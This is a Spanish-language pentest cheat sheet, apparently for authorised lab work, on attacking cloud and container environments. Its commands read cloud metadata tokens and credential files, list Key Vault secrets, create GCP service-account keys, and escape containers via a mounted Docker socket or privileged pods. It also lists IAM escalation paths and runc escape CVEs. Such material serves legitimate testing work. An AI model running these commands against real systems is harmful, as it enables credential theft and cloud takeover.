# CLOUD & CONTAINERS — AWS/Azure/GCP + Docker/Kubernetes

## Detección temprana (¿dónde estoy?)

```bash
# ¿Metadata service accesible? (desde instancia o pod comprometido)
curl http://169.254.169.254/latest/meta-data/                     # AWS v1
curl -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"                 # AWS v2 (IMDSv2)
curl -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"  # GCP
# Credenciales en variables de entorno / archivos:
env | grep -Ei "aws|azure|gcp|google|kube"
cat ~/.aws/credentials ~/.aws/config 2>/dev/null
find / -name "credentials.json" -o -name "*.pem" -o -name "*.pfx" 2>/dev/null | grep -v proc
# ¿Dentro de contenedor?
ls /.dockerenv 2>/dev/null; cat /proc/1/cgroup | head
```

## AWS

```bash
aws sts get-caller-identity                       # quién soy realmente
aws iam list-attached-user-policies --user-name X # ¿qué tengo?
# Si faltan permisos para enumerar IAM → probar roles asumibles y recursos directos (s3 ls)
aws s3 ls                                         # buckets = backups/código/creds habitualmente
```

**Rutas de privesc IAM a comprobar sistemáticamente** (mapa mental de permisos → escalada):
- `iam:CreatePolicyVersion` / `iam:SetDefaultPolicyVersion` → versión maliciosa de política propia.
- `iam:PassRole` + `ec2:RunInstances` / `lambda:CreateFunction` → adjunta rol privilegiado a recurso que controlas.
- `sts:AssumeRole` sobre roles amplios; `iam:CreateAccessKey` sobre usuarios admin.
- `ssm:GetParameters*`, `secretsmanager:GetSecretValue*`, `kms:Decrypt` → credenciales almacenadas.
- EC2 user data / launch templates: scripts de arranque con passwords embebidas.
- Herramienta recomendada para grafo de permisos: `pmapper` o `escalation-check` style scripts (privesc-library/aws_escalation_paths como referencia viva).

## Azure

```powershell
az ad signed-in-user-info            # identidad actual
az role assignment list --all       # buscar Global Admin / roles privilegiados
az keyvault list ; az keyvault secret list --vault-name X   # vaults primero
Get-AzVM | Select Name              # VMs accesibles
Get-AzVM | Get-AzVMAccessExtension   # extensiones VMAccess históricas llevan passwords
az vm run-command invoke ...         # shell directo si tienes permisos Contributor/VM Operator
```
**Cadenas frecuentes**: Managed Identity sin restricción → acceso a KeyVault desde la VM → credenciales de admin. Runbook credentials de Azure Automation. Service Principal con `Owner` → todo.

### Lectura de flags/archivos vía SMB backup-intent como fallback de WinRM
Ver `modules/privesc-linux-windows.md` (sección WinRM no es solo credenciales) — en HTB Unclaimed se validó que WinRM puede denegarse aunque una identidad de prueba tenga un camino de lectura SMB2 BackupRequest. El efecto depende de permisos efectivos y debe probarse en el lab; el script requiere host incluido en scope R33 (`resources/scripts/smb_backup_read.py`).

## GCP

```bash
gcloud auth activate-service-account --key-file=creds.json
gcloud projects list
gcloud iam service-accounts list
# Rol crítico abusable: roles/iam.serviceAccountTokenCreator
gcloud iam service-accounts keys create /tmp/key.json \
  --iam-account=SA@PROJECT.iam.gserviceaccount.com    # impersona SA más privilegiada
gsutil ls                          # buckets públicos o listables = oro
```

## Docker breakout

Desde dentro del contenedor:
```bash
id; capsh --print                  # capabilities actuales
ls -la /var/run/docker.sock        # socket montado = escape directo:
docker -H unix:///var/run/docker.sock run -v /:/host --privileged alpine chroot /host sh
mount /dev/vda1 /mnt               # si CAP_SYS_ADMIN: montar FS del host
# En CI runners: env vars de registry/tokens del pipeline ($CI_REGISTRY_PASSWORD etc.)
# Historial de imágenes: docker history / dive → build args con secrets filtrados
```

### runc escapes recientes (verificar versión SIEMPRE dentro de contenedores)

| CVE | Condición | Vector |
|---|---|---|
| CVE-2025-31133 | runc <1.2.8 (<1.3.3, <1.4.0-rc.3) | Sustituir `/dev/null` por symlink → maskedPaths bypass → escritura a `/proc/sys/kernel/core_pattern` → escape |
| CVE-2025-52565 | runc ≥1.0.0-rc3 sin parche | Races sobre mount de `/dev/console` (`/dev/pts/$n` symlink) → procfs RW |
| CVE-2025-52881 | todas las versiones pre-parche | Redirects de escritura a /proc bypassando LSM relabeling → `/proc/sysrq-trigger`, `core_pattern` |
| CVE-2024-21626 "Leaky Vessels" | runc ≤v1.1.11 | FD leak + workdir del host en `runc exec/run` o Dockerfile malicioso |

Prerrequisito común: poder lanzar contenedores con mounts custom (imagen/Dockerfile propio, `RUN --mount=…`) — típico en multi-tenant, CI y sandboxes donde el usuario puede construir su propia imagen. Mitigaciones que invalidan la ruta: user namespaces/rootless containers.

## Kubernetes

Puertos clave: **6443** API server · **10250** kubelet (exec sin auth frecuente) · **2379** etcd (claves del cluster) · dashboards en 8001+.

```bash
kubectl auth can-i --list                    # SIEMPRE primero
kubectl get pods,secrets,svc -A              # visibilidad cross-namespace
kubectl get pods -A -o json | jq '.items[]|{n:.metadata.name,p:.spec.containers[].securityContext.privileged}'  
kubectl exec -it privileged-pod -n ns -- chroot /host       # escape estándar
# Tokens: /var/run/secrets/kubernetes.io/serviceaccount/{token,ca.crt,namespace}
```

**Regla del módulo**: cualquier token/rol conseguido aquí se re-cruza con Cloud (IRSA/GKE Workload Identity): K8s→IAM es una CHAIN típica que vale más que cada hallazgo aislado.

## ATT&CK Cloud mapping
T1078 valid accounts · T1552 unsecured credentials:files · T1098 account manipulation · T1528 steal application access token · T1610 deploy container · T1613 container administration command · T1567 exfiltration to cloud storage

## Anti-falso-positivo específico
Un comando que falla ≠ falta de permiso global: distingue *explicit deny* vs *implicit deny* vs sintaxis errónea (`--debug`). Verifica con segunda llamada al servicio (ej.: `s3 ls` fallido vs `s3api head-bucket`) antes de descartar acceso.
